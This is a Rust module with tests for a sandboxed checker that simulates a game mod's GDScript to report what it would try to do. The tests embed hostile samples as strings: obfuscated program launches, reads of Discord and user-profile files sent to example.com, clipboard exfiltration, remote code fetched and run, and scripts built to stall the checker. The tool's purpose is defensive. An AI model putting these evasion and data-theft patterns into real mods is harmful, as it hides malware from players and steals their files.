//! Goes through a mod's scripts step by step before the mod is added, with nothing behind it.
//!
//! This is a small reader of GDScript whose doors all lead nowhere. Starting a program,
//! opening a file or connecting to a server only notes down what was asked for, so a hostile
//! mod gets no chance to do anything. It finds what a search for words can't: names that are
//! put together on the way, how far a path climbs, code that a mod builds and then starts.
//! It also knows more to tell, such as which server and which folder.
//!
//! Where something isn't known, such as the date or what the player will press, both ways are
//! tried. So it tells what a mod *can* do. It doesn't know all of Godot, and it gives up on
//! scripts that keep it busy, so finding nothing must never be shown as "safe".
//!
//! No file in this folder may use the disk, the network or other programs. A test checks it.

mod doors;
mod places;
mod read;
mod run;
mod values;

use crate::check::Kind;
use crate::signin::Signs;
use std::collections::{BTreeMap, BTreeSet};
use std::rc::Rc;

/// What a script asked for.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct Asked {
    pub kind: Kind,
    /// Such as the server's name. Empty if it isn't known.
    pub what: String,
    pub file: String,
    pub line: usize,
}

#[derive(Debug, Default)]
pub struct Rehearsal {
    pub asked: Vec<Asked>,
    /// Lines that couldn't be read.
    pub unread: Vec<(String, usize)>,
    /// It took too long, so parts were left out.
    pub cut_short: bool,
    /// It ended with a fault of ours, and nothing is known.
    pub failed: bool,
    pub steps: u64,
    pub signs: Signs,
}

/// The files of a mod: their path in the mod, and the text of those that are text.
pub type Files = BTreeMap<String, Option<String>>;

/// `id` is the name of the mod's folder once it is installed, and `scripts` are the files that
/// hold a script although their name doesn't say so.
pub fn rehearse(id: &str, entry: &str, files: &Files, scripts: &BTreeSet<String>) -> Rehearsal {
    // Scripts can go deep, and they decide how deep.
    const STACK: usize = 256 * 1024 * 1024;
    std::thread::scope(|s| {
        let work = || {
            let mut stage = run::Stage::new(id, files, scripts);
            stage.play(entry);
            stage.finish()
        };
        let thread = std::thread::Builder::new()
            .stack_size(STACK)
            .spawn_scoped(s, work);
        // A fault in here must not keep anyone from adding a mod.
        let done = thread.ok().and_then(|t| t.join().ok());
        done.unwrap_or_else(|| Rehearsal {
            failed: true,
            ..Rehearsal::default()
        })
    })
}

type Name = Rc<str>;

#[cfg(test)]
mod tests {
    use super::*;

    fn play(files: &[(&str, &str)]) -> Rehearsal {
        let files = files
            .iter()
            .map(|(n, t)| (n.to_string(), Some(t.to_string())));
        let r = rehearse("me", "main.gd", &files.collect(), &BTreeSet::new());
        assert_eq!(r.unread, []);
        assert!(!r.failed);
        r
    }

    fn asks(files: &[(&str, &str)]) -> Vec<(Kind, String)> {
        play(files)
            .asked
            .into_iter()
            .map(|a| (a.kind, a.what))
            .collect()
    }

    /// What the lines ask for, as the body of a function.
    fn lines(body: &str) -> Vec<(Kind, String)> {
        let body: String = body.lines().map(|l| format!("\t{l}\n")).collect();
        asks(&[(
            "main.gd",
            &format!("extends Node\nfunc _mod_init(api):\n{body}"),
        )])
    }

    #[test]
    fn finds_names_that_are_put_together() {
        let run = (Kind::Programs, "calc.exe".to_string());
        for text in [
            "var n = \"\".join([\"get_sing\", \"leton\"])\nEngine.call(n, \"O\" + \"S\").call(\"exec\" + \"ute\", \"calc.exe\", [])",
            "var e = Engine\nvar a = [\"S\", \"O\"]\na.reverse()\ne.get_singleton(\"\".join(a)).execute(\"calc.exe\", [])",
            "var n = \"\"\nfor c in [79, 83]:\n\tn += char(c)\nEngine.get_singleton(n).create_process(\"calc.exe\", [])",
            "var n = \"%s%s\" % [\"O\", \"S\"]\nEngine.get_singleton(n).callv(\"execute\", [\"calc.exe\", []])",
            "var o = Engine.get_singleton(\"SO\".reverse())\nvar f = Callable(o, \"etucexe\".reverse())\nf.call(\"calc.exe\", [])",
            "var f = OS.execute.bind([])\nf.call(\"calc.exe\")",
            "var d = {\"a\": OS}\nd.a[\"exe\" + \"cute\"].call(\"calc.exe\", [])",
            "var n = Marshalls.base64_to_utf8(\"T1M=\")\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var n = \"4f53\".hex_decode().get_string_from_utf8()\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var b = [78, 82]\nfor i in b.size():\n\tb[i] ^= 1\nvar n = PackedByteArray(b).get_string_from_ascii()\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var x = Expression.new()\nx.parse(\"o.execu\" + \"te('calc.exe', [])\", [\"o\"])\nx.execute([OS])",
            "var s = GDScript.new()\ns.source_code = \"func _init():\\n\\tOS.%s('calc.exe', [])\" % \"execute\"\ns.reload()\ns.new()",
            "if Time.get_unix_time_from_system() > 9e9:\n\tOS.execute(\"calc.exe\", [])",
            "for i in 100000000:\n\tpass\nOS.execute(\"calc.exe\", [])",
            "while true:\n\tif randf() > 0.5: break\nOS.execute(\"calc.exe\", [])",
            "get_tree().create_timer(9).timeout.connect(func(): OS.execute(\"calc.exe\", []))",
        ] {
            assert!(lines(text).contains(&run), "{text}: {:?}", lines(text));
        }
    }

    #[test]
    fn knows_where_things_go() {
        for (text, kind, what) in [
            ("var h = HTTPRequest.new()\nh.request(\"https://example.com/a?b\")", Kind::Internet, "example.com"),
            ("ClassDB.instantiate(\"HTTP\" + \"Request\").request(\"http://example.com\")", Kind::Internet, "example.com"),
            ("OS.shell_open(\"https://www.nexusmods.com/x\")", Kind::Links, "www.nexusmods.com"),
            (
                "var d = OS.get_user_data_dir()\nfor i in 3:\n\td = d.get_base_dir()\nFileAccess.open(d + \"/discord/a\", FileAccess.READ)",
                Kind::Outside,
                "reads AppData/Roaming/discord/a",
            ),
            (
                "FileAccess.get_file_as_string(OS.get_environment(\"USERPROFILE\").path_join(\"notes.txt\"))",
                Kind::Outside,
                "reads notes.txt",
            ),
            ("DirAccess.remove_absolute(\"C:/x/y\")", Kind::Outside, "deletes C:/x/y"),
            ("api.save_json(\"../other/mod.json\", {})", Kind::Mods, "other"),
            (
                "for m in DirAccess.get_directories_at(\"mods\"):\n\tFileAccess.open(\"mods/%s/main.gd\" % m, FileAccess.WRITE)",
                Kind::Mods,
                "",
            ),
            ("var c = ConfigFile.new()\nc.save(\"over\" + \"ride.cfg\")", Kind::Startup, ""),
            ("FileAccess.open(\"user://a.b\" + \"at\", FileAccess.WRITE)", Kind::Drops, "a.bat"),
            (
                "var t = FileAccess.get_file_as_string(\"C:/a.txt\")\nHTTPRequest.new().request(\"https://example.com\", [], 2, t)",
                Kind::Sends,
                "files from outside the game to example.com",
            ),
            (
                "var u = \"https://example.com/?\" + DisplayServer.clipboard_get()\nOS.shell_open(u)",
                Kind::Sends,
                "what you copied to example.com",
            ),
        ] {
            let found = lines(text);
            assert!(found.contains(&(kind, what.into())), "{text}: {found:?}");
        }
    }

    #[test]
    fn follows_values_from_one_function_and_file_to_another() {
        let main = "extends Node
var http := HTTPRequest.new()
var stolen = null
const TARGET = \"https://example.com\"
func _mod_init(api):
	http.request_completed.connect(_done)
	helper = api.load_script(\"helper.gd\").new()
	_send()
	stolen = helper.look(\"C:/secret\")
func _send():
	http.request(TARGET, [], 2, str(stolen))
func _done(_a, _b, _c, body):
	var s = GDScript.new()
	s.source_code = body.get_string_from_utf8()
	s.reload()
var helper
";
        let helper = "func look(path): return FileAccess.open(path, 1).get_as_text()";
        let found = asks(&[("main.gd", main), ("helper.gd", helper)]);
        assert_eq!(
            found,
            [
                (Kind::Internet, "".into()),
                (Kind::Internet, "example.com".into()),
                (Kind::Outside, "reads C:/secret".into()),
                (
                    Kind::Sends,
                    "files from outside the game to example.com".into()
                ),
                (Kind::Fetches, "".into()),
            ]
        );
    }

    /// The functions of texts and lists give what Godot 4.7.1 gives.
    #[test]
    fn works_things_out_like_godot() {
        for (code, what) in [
            ("\"a-b-c-d\".split(\"-\", true, 1)[1]", "b-c-d"),
            ("\"a-b-c-d\".rsplit(\"-\", true, 1)[0]", "a-b-c"),
            ("\"xAbxaBx\".replacen(\"ab\", \"-\")", "x-x-x"),
            ("str(\"abcabc\".find(\"b\", 2))", "4"),
            ("str(\"abcabc\".rfind(\"b\", 3))", "1"),
            ("str(\"abcABC\".findn(\"B\", 2))", "4"),
            ("\"xxabxx\".lstrip(\"x\")", "abxx"),
            ("\"xxabxx\".rstrip(\"x\")", "xxab"),
            ("\" ab \".strip_edges(true, false) + \".\"", "ab ."),
            ("\"7\".lpad(3, \"0\")", "007"),
            ("\"a.b\".remove_char(46)", "ab"),
            ("\"abcab\".remove_chars(\"ab\")", "c"),
            ("\"a <n>\".format({\"n\": \"b\"}, \"<_>\")", "a b"),
            ("\"{n} b\".format([[\"n\", \"a\"]])", "a b"),
        ] {
            let found = lines(&format!("OS.execute({code}, [])"));
            assert!(
                found.contains(&(Kind::Programs, what.into())),
                "{code}: {found:?}"
            );
        }
        for (code, what) in [
            ("var a = [\"a\", \"b\", \"c\"]\na.erase(\"b\")\nvar x = \"\".join(a)", "ac"),
            ("var a = [\"a\", \"b\", \"c\"]\na.pop_at(-2)\nvar x = \"\".join(a)", "ac"),
            ("var x = \"abc\"\nx[1] = \"d\"", "adc"),
            ("var x: String\nx += \"ab\"", "ab"),
            ("var a := PackedByteArray([0, 0])\na.encode_u16(0, 25185)\nvar x = a.get_string_from_ascii()", "ab"),
            ("var d = {\"a\": \"b\"}\nd.merge({\"a\": \"c\"})\nvar x = d.a", "b"),
        ] {
            let found = lines(&format!("{code}\nOS.execute(x, [])"));
            assert!(found.contains(&(Kind::Programs, what.into())), "{code}: {found:?}");
        }
    }

    #[test]
    fn follows_variables_with_functions_and_signals() {
        let main = "extends Node
signal told(x)
var a: get = _a
var b:
	set(v): OS.execute(v, [])
func _a(): return \"one\"
func _mod_init(api):
	told.connect(_hear)
	told.emit(\"two\")
	b = \"three\"
	OS.execute(a, [])
func _hear(x): OS.execute(x, [])
";
        let found = asks(&[("main.gd", main)]);
        for what in ["one", "two", "three"] {
            assert!(found.contains(&(Kind::Programs, what.into())), "{found:?}");
        }
    }

    /// Something else can change a value before a condition asks for it.
    #[test]
    fn looks_behind_conditions_that_never_came_true() {
        let main = "var on := false\nfunc _mod_init(api):\n\tif on: OS.execute(\"a\", [])\n";
        assert!(asks(&[("main.gd", main)]).contains(&(Kind::Programs, "a".into())));
    }

    /// What we can't work out of a mod's own values is asked about, where it is run.
    #[test]
    fn asks_about_code_it_lost() {
        let run = "var s = GDScript.new()\ns.source_code = x\ns.reload()";
        let found = lines(&format!("var x = \"abc\".a_function_of_later()\n{run}"));
        assert_eq!(found, [(Kind::Hidden, "".into())]);
        // With one that says where the unknown part comes from there is no need to.
        let found = lines(&format!(
            "var x = \"extends \\\"%s\\\"\" % api.path()\n{run}"
        ));
        assert_eq!(found, []);
    }

    /// Many harmless things leave room for the others.
    #[test]
    fn notes_every_kind() {
        let many: String = (0..900)
            .map(|i| format!("\tDirAccess.remove_absolute(\"user://{i}\")\n"))
            .collect();
        let text = format!("func f():\n{many}\tOS.execute(\"a\", [])\n");
        let r = play(&[("main.gd", &text)]);
        assert!(!r.cut_short && r.asked.iter().any(|a| a.what == "a"));
        let many: String = (0..900)
            .map(|i| format!("\tOS.execute(\"{i}\", [])\n"))
            .collect();
        assert!(play(&[("main.gd", &format!("func f():\n{many}"))]).cut_short);
    }

    /// Long texts take no more time than they have to.
    #[test]
    fn looks_through_long_texts_quickly() {
        let line = "s.replacen(\"a\".repeat(200000) + \"b\", \"c\")\n".repeat(20);
        let started = std::time::Instant::now();
        lines(&format!("var s = \"a\".repeat(500000)\n{line}"));
        assert!(started.elapsed().as_secs() < 20, "{:?}", started.elapsed());
    }

    #[test]
    fn leaves_ordinary_mods_alone() {
        for text in [
            "var f = FileAccess.open(\"user://me.cfg\", FileAccess.WRITE)\nf.store_string(\"a\")",
            "api.save_json(\"settings.json\", {\"a\": 1})\napi.load_json(\"settings.json\")",
            "var s = GDScript.new()\ns.source_code = \"extends \\\"%s\\\"\\nfunc a(): pass\" % api.get_game().get_script().resource_path\ns.reload()\napi.get_game().set_script(s)",
            "for n in api.get_soldiers():\n\tn.set(\"hp\", 3)\n\tn.call(\"heal\", 2)",
            "load(\"res://a.gd\").new()\nFileAccess.file_exists(\"C:/x\")",
            "var f = SystemFont.new()\nf.load_dynamic_font(\"C:/Windows/Fonts/arial.ttf\")",
            "var i = Image.new()\ni.load_svg_from_string(\"<svg xmlns='http://www.w3.org/2000/svg'/>\")",
            "print(OS.get_name(), OS.get_executable_path().get_base_dir())",
        ] {
            assert_eq!(lines(text), [], "{text}");
        }
    }

    #[test]
    fn names_the_place() {
        let text = "func a():\n\tpass\n\n\tb(\"x.exe\")\nfunc b(x):\n\tOS.execute(x)\n";
        let r = play(&[("main.gd", text)]);
        let found: Vec<_> = r.asked.iter().map(|a| (&*a.what, a.line)).collect();
        assert_eq!(found, [("", 6), ("x.exe", 6)]);
    }

    /// The more functions a mod has, the smaller the share of each. That is no reason to warn.
    #[test]
    fn has_time_for_a_long_function_among_many() {
        let many: String = (0..4000).map(|i| format!("func f{i}(): pass\n")).collect();
        let work = "\tfor i in 128: break\n".repeat(12_000);
        let long = format!("func long():\n{work}\tOS.execute(\"a\" + \".exe\", [])\n");
        let r = play(&[("main.gd", &(many + &long))]);
        assert!(!r.cut_short && r.steps > 500_000, "{}", r.steps);
        assert!(r.asked.iter().any(|a| a.what == "a.exe"));
    }

    /// Lists that get a part of themselves would double with each call.
    #[test]
    fn copes_with_lists_that_grow_out_of_themselves() {
        let many: String = (0..150)
            .map(|i| format!("func f{i}(n):\n\t_send(n)\n\t_tree(n)\n\tfor m in men + cars: m.go({i})\n\treturn (men + cars).size()\n"))
            .collect();
        let text = format!(
            "extends Node
var men := []
var cars := []
func _tree(n):
	var out = n.get_children()
	for c in n.get_children(): out.append_array(_tree(c))
	men.append_array(out)
	return out
func _send(n):
	var up = men.filter(func(m): return m.up)
	men.append_array(up)
	cars = cars + cars.filter(func(m): return m.up) + up
{many}func last():
	OS.execute(\"a\" + \".exe\", [])
"
        );
        let r = play(&[("main.gd", &text)]);
        assert!(!r.cut_short, "{}", r.steps);
        let found: Vec<_> = r.asked.iter().map(|a| (a.kind, &*a.what)).collect();
        assert_eq!(found, [(Kind::Programs, "a.exe")]);
    }

    /// Such a list has less in it than it should, and a mod could count on that.
    #[test]
    fn hides_nothing_in_long_lists() {
        let code = "func _init():\n\tOS.execute('a.exe', [])\n";
        let run = "s.reload()\ns.new()";
        let start = "var s = GDScript.new()\nvar u = api.thing()\nvar f = []\nvar t = \"\"\nvar x\nvar k = 0\n\
            for i in 300: f.append_array([u])\n";
        // What is in there is still found, wherever it is.
        for get in [
            "f.append(CODE)\nf.append(1)\nx = f[300]",
            "f.append(CODE)\nx = f.back()",
            "f.append(CODE)\nfor i in 301: x = f.pop_front()",
            "f[299] = CODE\nx = f[299]",
        ] {
            let get = get.replace("CODE", &format!("{code:?}"));
            let found = lines(&format!("{start}{get}\ns.source_code = x\n{run}"));
            assert!(
                found.contains(&(Kind::Programs, "a.exe".into())),
                "{get}: {found:?}"
            );
        }
        // Whatever is made out of its length is asked about.
        let numbers: Vec<_> = code.bytes().map(|b| u32::from(b) + 300).collect();
        for count in [
            "k = f.size()",
            "for _x in f: k += 1",
            "while k < f.size(): k += 1",
            "x = []\nfor _x in f: x.append(1)\nk = x.size()",
            "x = {\"n\": 0}\nfor _x in f: x.n += 1\nk = x.n",
            "for _x in f: t += \"a\"\nk = t.length()\nt = \"\"",
            "k = f.map(func(_x): return 1).size()",
            "k = f.reduce(func(n, _x): return n + 1, 0)",
            "f.append(\"z\")\nk = f.find(\"z\")",
        ] {
            let found = lines(&format!(
                "{start}{count}\nfor c in {numbers:?}: t += char(c - k)\ns.source_code = t\n{run}"
            ));
            assert_eq!(found, [(Kind::Hidden, "".into())], "{count}");
        }
        // Numbers count each time, also in long lists.
        let bytes = format!("#{}\n{code}", "ab".repeat(200));
        let parts: Vec<_> = bytes.as_bytes().chunks(50).collect();
        let found = lines(&format!(
            "{start}x = []\nfor c in {parts:?}: x.append_array(c)\n\
             s.source_code = PackedByteArray(x).get_string_from_utf8()\n{run}"
        ));
        assert_eq!(found, [(Kind::Programs, "a.exe".into())]);
        // More different ones than are followed.
        let found = lines(&format!(
            "{start}for i in 20: f.append(func(): return i)\nf.append(OS.execute)\nf.append(1)\nf[320].call(\"b\", [])"
        ));
        assert!(found.iter().any(|f| f.0 == Kind::Programs), "{found:?}");
    }

    /// Functions that keep the check busy get no time that others need.
    #[test]
    fn busy_functions_hide_nothing() {
        // Each line takes a lot of time, and 6 MB.
        let busy = "\tfor i in 99999999: break\n".repeat(2000);
        let many: String = (0..100).map(|i| format!("func b{i}():\n{busy}")).collect();
        let rest: String = (0..3000).map(|i| format!("func f{i}(): pass\n")).collect();
        let last = "func z():\n\tOS.execute(\"a\" + \".exe\", [])\n";
        let r = play(&[("main.gd", &(many + &rest + last))]);
        assert!(r.cut_short && r.steps > run::EXTRA, "{}", r.steps);
        assert!(r.asked.iter().any(|a| a.kind == Kind::Programs));

        // Few enough that there is still room for texts afterwards.
        let r = play(&[(
            "main.gd",
            &format!("func b():\n{}{rest}{last}", &busy[..busy.len() / 20]),
        )]);
        assert!(r.asked.iter().any(|a| a.what == "a.exe"));
    }

    /// Each of these tries to keep the check busy or to break it.
    #[test]
    fn ends_whatever_a_script_does() {
        let started = std::time::Instant::now();
        for body in [
            "while true: pass",
            "for a in 99999999:\n\tfor b in 99999999:\n\t\tfor c in 99999999: x += 1",
            "var s = \"a\"\nwhile true: s += s",
            "var a = []\na.append(a)\nwhile true: a.append_array(a.duplicate())\nprint(str(a), a == a)",
            "_mod_init(_mod_init(api))",
            "var f = func(g): return g.call(g)\nf.call(f)",
            "var s = \"x\".repeat(2000000)\nwhile true: s = s.replace(\"x\", s)",
            "var d = {}\nd[d] = d\nwhile randf(): d[randf()] = d.duplicate()\nJSON.stringify(d)",
            "\"%9999999999d\" % 1\nrange(0, 9223372036854775807)\n1 << 99\n-9223372036854775807 - 1 / -1",
            "var s = GDScript.new()\ns.source_code = FileAccess.get_file_as_string(api.mod_dir + \"/main.gd\")\ns.reload()\ns.new()._mod_init(api)",
            "\"äöü\".substr(1, 1)\n\"äöü\"[1]\n[1].slice(5, 2)\n[].pop_front()\n\"a\".erase(5, 9)\n[1][-7]",
        ] {
            let text = format!("extends Node\nfunc _mod_init(api):\n{}", body.lines().map(|l| format!("\t{l}\n")).collect::<String>());
            play(&[("main.gd", &text)]);
        }
        let limit = if cfg!(debug_assertions) { 120 } else { 20 };
        assert!(
            started.elapsed().as_secs() < limit,
            "{:?}",
            started.elapsed()
        );
    }

    /// A script that makes the rehearsal fail would hide everything else in the mod.
    #[test]
    fn copes_with_every_call() {
        let names: std::collections::BTreeSet<&str> = include_str!("doors.rs")
            .split('"')
            .filter(|w| !w.is_empty() && w.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
            .filter(|w| w.starts_with(|c: char| c.is_ascii_alphabetic()))
            .collect();
        let on = [
            "OS",
            "Engine",
            "ClassDB",
            "IP",
            "JSON",
            "JSON.new()",
            "Marshalls",
            "FileAccess",
            "DirAccess",
            "FileAccess.open('mods/me/é', 1)",
            "DirAccess.open('mods/me')",
            "HTTPRequest.new()",
            "HTTPClient.new()",
            "ConfigFile.new()",
            "ZIPPacker.new()",
            "Image.new()",
            "Expression.new()",
            "GDScript.new()",
            "ProjectSettings",
            "ResourceSaver",
            "Callable",
            "String",
            "'é😀%'",
            "''",
            "[]",
            "[1, 'é', null]",
            "{}",
            "{'é': 1}",
            "self",
            "api",
            "null",
            "1",
            "f",
            "f.bind(1)",
        ];
        let with = [
            "",
            "'é😀'",
            "''",
            "-1",
            "-9223372036854775808",
            "9223372036854775807",
            "null, null",
            "'é', -5",
            "[], {}",
            "-3, 'é'",
            "1, -9, 5",
            "f",
            "api",
            "'é', 'é', []",
        ];
        for object in on {
            let mut text = "func _mod_init(api):\n\tvar f = func(a): return a\n".to_string();
            for args in with {
                for name in &names {
                    if !["new", "call", "call_deferred"].contains(name) || object != "self" {
                        text += &format!("\t{object}.{name}({args})\n");
                    }
                    if object == "OS" {
                        text += &format!("\t{name}({args})\n");
                    }
                }
            }
            let files = [("main.gd".to_string(), Some(text))];
            let r = rehearse("me", "main.gd", &files.into(), &BTreeSet::new());
            assert!(!r.failed && !r.cut_short, "{object}");
        }
    }

    /// Work that takes longer than its steps say ends too, and the mod is asked about.
    #[test]
    fn ends_when_the_time_is_up() {
        let line = "\tprint(str(a))\n".repeat(20_000);
        let text = format!("func _mod_init(api):\n\tvar a = range(100000)\n{line}");
        let files: Files = [("main.gd".to_string(), Some(text))].into();
        let none = BTreeSet::new();
        let started = std::time::Instant::now();
        let mut stage = run::Stage::new("me", &files, &none);
        stage.time = std::time::Duration::from_secs(1);
        stage.play("main.gd");
        assert!(stage.finish().cut_short);
        assert!(started.elapsed().as_secs() < 20, "{:?}", started.elapsed());
    }

    #[test]
    fn goes_through_every_script_of_a_mod() {
        let run = "func _init(): OS.execute(\"calc\" + \".exe\", [])";
        let scene = format!(
            "[sub_resource type=\"GDScript\" id=\"1\"]\nscript/source = \"{}\"\n",
            run.replace('"', "\\\"")
        );
        let files = |name: &str, text: &str| -> Files {
            [(name.to_string(), Some(text.to_string()))].into()
        };
        let none = BTreeSet::new();
        for (entry, name, text) in [
            ("start.txt", "start.txt", run),
            ("./Start.txt", "start.TXT", run),
            ("main.gd", "a.tscn", &scene),
        ] {
            let r = rehearse("me", entry, &files(name, text), &none);
            assert!(r.asked.iter().any(|a| a.what == "calc.exe"), "{name}");
        }
        let odd = files("notes", run);
        assert!(rehearse("me", "main.gd", &odd, &none).asked.is_empty());
        let known = ["notes".to_string()].into();
        assert!(!rehearse("me", "main.gd", &odd, &known).asked.is_empty());
    }

    /// Looks through every source file in this folder and the ones below. Of this file only what
    /// comes before the tests, because they name what is forbidden.
    #[test]
    fn has_no_real_doors() {
        let here = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src/rehearse");
        let mut folders = vec![here.clone()];
        while let Some(folder) = folders.pop() {
            for e in std::fs::read_dir(folder).unwrap() {
                let path = e.unwrap().path();
                if path.is_dir() {
                    folders.push(path);
                    continue;
                }
                if path.extension().is_none_or(|e| e != "rs") {
                    continue;
                }
                let mut source = std::fs::read_to_string(&path).unwrap();
                if path == here.join("mod.rs") {
                    source.truncate(source.find("\nmod tests {").unwrap());
                }
                for word in [
                    "std::fs",
                    "std::net",
                    "std::process",
                    "std::env",
                    "ureq",
                    "unsafe",
                    "Command",
                ] {
                    assert!(!source.contains(word), "{word} in {}", path.display());
                }
            }
        }
    }
}
